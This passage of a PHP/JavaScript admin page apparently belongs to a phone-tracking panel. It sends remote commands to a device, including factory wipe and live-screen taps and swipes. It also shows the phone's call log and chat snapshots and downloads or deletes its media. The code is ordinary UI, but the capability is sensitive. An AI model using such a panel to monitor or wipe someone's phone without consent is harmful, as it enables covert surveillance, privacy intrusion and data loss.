            headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'X-CSRF-TOKEN': trkCsrfToken() },
            body: JSON.stringify({ device_id: DEVICE_ID, command: cmd, params: { file_id: fileId || 0, path: path || '', mime: mime || '' } })
        })
            .then(function (r) { return r.json(); })
            .then(function (res) { toast(res && res.message ? res.message : 'Command queued.', !!(res && res.success)); refreshDevice(); })
            .catch(function () { toast('Failed to queue file command.', false); });
    };
    function sendWatch(active) {
        watchActive = !!active;
        var url = ADMIN_URL + '/tracker/device/' + DEVICE_ID + '/watch';
        var tok = trkCsrfToken();
        var body = JSON.stringify({ active: active ? 1 : 0, csrf_test_name: tok });
        var hdrs = { 'Content-Type': 'application/json', 'Accept': 'application/json' };
        if (tok) hdrs['X-CSRF-TOKEN'] = tok;
        try {
            fetch(url, { method: 'POST', credentials: 'same-origin', keepalive: true, headers: hdrs, body: body }).catch(function () {});
        } catch (e) {}
    }
    function startWatch() {
        if (watchTimer) return;
        sendWatch(true);
        watchTimer = setInterval(function () { if (!document.hidden) sendWatch(true); }, 4000);
    }
    function stopWatch() {
        if (watchTimer) { clearInterval(watchTimer); watchTimer = null; }
        if (watchActive) sendWatch(false);
    }
    document.addEventListener('visibilitychange', function () {
        if (document.hidden) stopWatch(); else startWatch();
    });
    window.addEventListener('pagehide', stopWatch);
    window.addEventListener('beforeunload', stopWatch);

    // ---- Commands ----
    function postCommand(command, params, label, btn, extra) {
        var payload = { device_id: DEVICE_ID, command: command };
        if (params && Object.keys(params).length) payload.params = params;
        if (extra) Object.assign(payload, extra);
        if (btn) btn.disabled = true;
        return fetch(ADMIN_URL + '/tracker/command', {
            method: 'POST',
            credentials: 'same-origin',
            headers: { 'Content-Type': 'application/json', 'Accept': 'application/json' },
            body: JSON.stringify(payload)
        })
        .then(function (r) { return r.json().then(function (j) { return { ok: r.ok, j: j }; }); })
        .then(function (res) {
            if (res.j && res.j.success) {
                toast(res.j.message || (label + ' sent.'), true);
                setTimeout(refreshDevice, 350);
                setTimeout(refreshDevice, 1200);
            } else {
                toast((res.j && res.j.message) || 'Command failed.', false);
            }
        })
        .catch(function () { toast('Network error while sending command.', false); })
        .finally(function () { if (btn) btn.disabled = false; });
    }

    function sendCommand(btn) {
        var command = btn.getAttribute('data-command');
        var label = btn.getAttribute('data-label') || command;
        var confirmText = btn.getAttribute('data-confirm') || '';

        function doSend(extra) {
            postCommand(command, null, label, btn, extra);
        }

        if (command === 'wipe') {
            if (window.NurDialog && window.NurDialog.prompt) {
                window.NurDialog.prompt('This will FACTORY RESET the phone and erase all data permanently. Type WIPE to confirm:', '', { title: 'Factory Wipe' })
                    .then(function (val) {
                        if (val && String(val).trim().toUpperCase() === 'WIPE') doSend({ confirm: 'WIPE' });
                        else toast('Wipe cancelled. Confirmation text did not match.', false);
                    });
            } else {
                var v = prompt('This will FACTORY RESET the phone and erase all data permanently. Type WIPE to confirm:');
                if (v && v.trim().toUpperCase() === 'WIPE') doSend({ confirm: 'WIPE' });
            }
            return;
        }
        if (confirmText) {
            if (window.NurDialog && window.NurDialog.confirm) {
                window.NurDialog.confirm(confirmText, { title: label }).then(function (ok) { if (ok) doSend(); });
            } else if (confirm(confirmText)) {
                doSend();
            }
            return;
        }
        doSend();
    }

    document.querySelectorAll('.trk-action-btn').forEach(function (btn) {
        btn.addEventListener('click', function () {
            if (btn.getAttribute('data-command')) sendCommand(btn);
            else if (btn.getAttribute('data-menu-action')) handleMenuAction(btn);
        });
    });

    // ---- Live screen controls (tap & swipe) ----
    var liveImgEl = document.getElementById('trkLiveImg');
    if (liveImgEl) {
        var liveDrag = null;
        function normPt(ev) {
            var rect = liveImgEl.getBoundingClientRect();
            if (!rect.width || !rect.height) return null;
            var x = (ev.clientX - rect.left) / rect.width;
            var y = (ev.clientY - rect.top) / rect.height;
            if (x < 0 || x > 1 || y < 0 || y > 1) return null;
            return { x: Math.round(x * 10000) / 10000, y: Math.round(y * 10000) / 10000, cx: ev.clientX, cy: ev.clientY, t: Date.now() };
        }
        liveImgEl.addEventListener('dragstart', function (e) { e.preventDefault(); });
        liveImgEl.addEventListener('pointerdown', function (e) {
            if (e.button !== 0 && e.pointerType === 'mouse') return;
            var pt = normPt(e);
            if (!pt) return;
            liveDrag = pt;
            if (liveImgEl.setPointerCapture) { try { liveImgEl.setPointerCapture(e.pointerId); } catch (_) {} }
            e.preventDefault();
        });
        liveImgEl.addEventListener('pointerup', function (e) {
            if (!liveDrag) return;
            var start = liveDrag;
            liveDrag = null;
            var end = normPt(e);
            if (!end) return;
            var dist = Math.hypot(end.cx - start.cx, end.cy - start.cy);
            if (dist >= 18) {
                var dur = Math.max(150, Math.min(900, end.t - start.t));
                postCommand('swipe', { x1: start.x, y1: start.y, x2: end.x, y2: end.y, duration: dur }, 'Swipe', null);
            } else {
                postCommand('tap', { x: end.x, y: end.y }, 'Tap', null);
            }
        });
        liveImgEl.addEventListener('pointercancel', function () { liveDrag = null; });
    }
    document.querySelectorAll('[data-live-nav]').forEach(function (btn) {
        btn.addEventListener('click', function () {
            var cmd = btn.getAttribute('data-live-nav');
            postCommand(cmd, null, cmd.charAt(0).toUpperCase() + cmd.slice(1), btn);
        });
    });
    document.querySelectorAll('.trk-snap-tab').forEach(function (tab) {
        tab.addEventListener('click', function () { switchSnapTab(tab.getAttribute('data-snap-tab')); });
    });
    var filterClear = document.getElementById('trkSnapFilterClear');
    if (filterClear) filterClear.addEventListener('click', function () { setChatFilter(''); });

    // Call log client-side filter
    function applyCallLogFilter() {
        var q = (document.getElementById('trkCallSearch') ? document.getElementById('trkCallSearch').value : '').toLowerCase().trim();
        var t = (document.getElementById('trkCallTypeFilter') ? document.getElementById('trkCallTypeFilter').value : '').toLowerCase().trim();
        document.querySelectorAll('#trkCallBody tr').forEach(function (tr) {
            if (tr.children.length < 4) return;
            var txt = (tr.textContent || '').toLowerCase();
            var typeTxt = (tr.children[1].textContent || '').toLowerCase();
            var ok = (!q || txt.indexOf(q) >= 0) && (!t || typeTxt.indexOf(t) >= 0);
            tr.style.display = ok ? '' : 'none';
        });
    }
    var callSearchEl = document.getElementById('trkCallSearch');
    var callTypeEl = document.getElementById('trkCallTypeFilter');
    if (callSearchEl) callSearchEl.addEventListener('input', applyCallLogFilter);
    if (callTypeEl) callTypeEl.addEventListener('change', applyCallLogFilter);

    // Media selection & ZIP save
    var selectedMediaIds = new Set();
    function syncMediaSelectionUi() {
        var ids = Array.from(selectedMediaIds);
        var countEl = document.getElementById('trkMediaSelCount');
        var btn = document.getElementById('trkMediaDownloadBtn');
        var input = document.getElementById('trkMediaIdsInput');
        var delCountEl = document.getElementById('trkMediaDelCount');
        var delBtn = document.getElementById('trkMediaDeleteBtn');
        var delInput = document.getElementById('trkMediaDelIdsInput');
        if (countEl) countEl.textContent = String(ids.length);
        if (btn) btn.disabled = ids.length === 0;
        if (input) input.value = ids.join(',');
        if (delCountEl) delCountEl.textContent = String(ids.length);
        if (delBtn) delBtn.disabled = ids.length === 0;
        if (delInput) delInput.value = ids.join(',');
    }
    document.addEventListener('change', function (e) {
        var cb = e.target && e.target.getAttribute ? e.target : null;
        if (!cb || !cb.hasAttribute('data-media-select')) return;
        var id = String(cb.getAttribute('data-media-select'));
        var card = cb.closest ? cb.closest('.trk-media-item') : null;
        if (cb.checked) {
            selectedMediaIds.add(id);
            if (card) card.classList.add('selected');
        } else {
            selectedMediaIds.delete(id);
            if (card) card.classList.remove('selected');
        }
        syncMediaSelectionUi();
    });
    var selAllBtn = document.getElementById('trkMediaSelectAll');
    if (selAllBtn) selAllBtn.addEventListener('click', function () {
        document.querySelectorAll('[data-media-select]').forEach(function (cb) {
            cb.checked = true;
            selectedMediaIds.add(String(cb.getAttribute('data-media-select')));
            var card = cb.closest ? cb.closest('.trk-media-item') : null;
            if (card) card.classList.add('selected');
        });
        syncMediaSelectionUi();
    });
    var clearSelBtn = document.getElementById('trkMediaClearSel');
    if (clearSelBtn) clearSelBtn.addEventListener('click', function () {
        selectedMediaIds.clear();
        document.querySelectorAll('[data-media-select]').forEach(function (cb) {
            cb.checked = false;
            var card = cb.closest ? cb.closest('.trk-media-item') : null;
            if (card) card.classList.remove('selected');
        });
        syncMediaSelectionUi();
    });
    var dlForm = document.getElementById('trkMediaDownloadForm');
    if (dlForm) dlForm.addEventListener('submit', function (e) {
        syncMediaSelectionUi();
        if (selectedMediaIds.size === 0) {
            e.preventDefault();
            toast('Select at least one image first.', false);
        }
    });
    var bulkDelForm = document.getElementById('trkMediaDeleteForm');
    if (bulkDelForm) bulkDelForm.addEventListener('submit', function (e) {
        syncMediaSelectionUi();
        if (selectedMediaIds.size === 0) {
            e.preventDefault();
            toast('Select at least one item first.', false);
            return;
        }
        if (!confirm('Delete ' + selectedMediaIds.size + ' selected media item(s) permanently?')) {
            e.preventDefault();
        }
    });

    // Media delete (delegated)
    document.addEventListener('click', function (e) {
        var del = e.target.closest ? e.target.closest('[data-media-delete]') : null;
        if (!del) return;
        var id = del.getAttribute('data-media-delete');
        function doDel() {
            fetch(ADMIN_URL + '/tracker/media/' + id + '/delete', { method: 'POST', credentials: 'same-origin', headers: { 'Accept': 'application/json' } })
                .then(function (r) { return r.json(); })
                .then(function (j) {
                    if (j && j.success) { toast('Media deleted.', true); refreshDevice(); }
                    else toast((j && j.message) || 'Delete failed.', false);
                })
                .catch(function () { toast('Network error.', false); });
        }
        if (window.NurDialog && window.NurDialog.confirm) {
            window.NurDialog.confirm('Delete this media file?', { title: 'Delete Media' }).then(function (ok) { if (ok) doDel(); });
        } else if (confirm('Delete this media file?')) {
            doDel();
        }
    });

    var refreshBtn = document.getElementById('trkRefreshDevice');
    if (refreshBtn) refreshBtn.addEventListener('click', function () { refreshDevice(); toast('Device refreshed.', true); });

    initMap();
    refreshDevice();
    startWatch();
    setInterval(refreshDevice, 1500);
})();
</script>
<?php endif; ?>

<?php require_once dirname(__DIR__) . '/includes/footer.php'; ?>
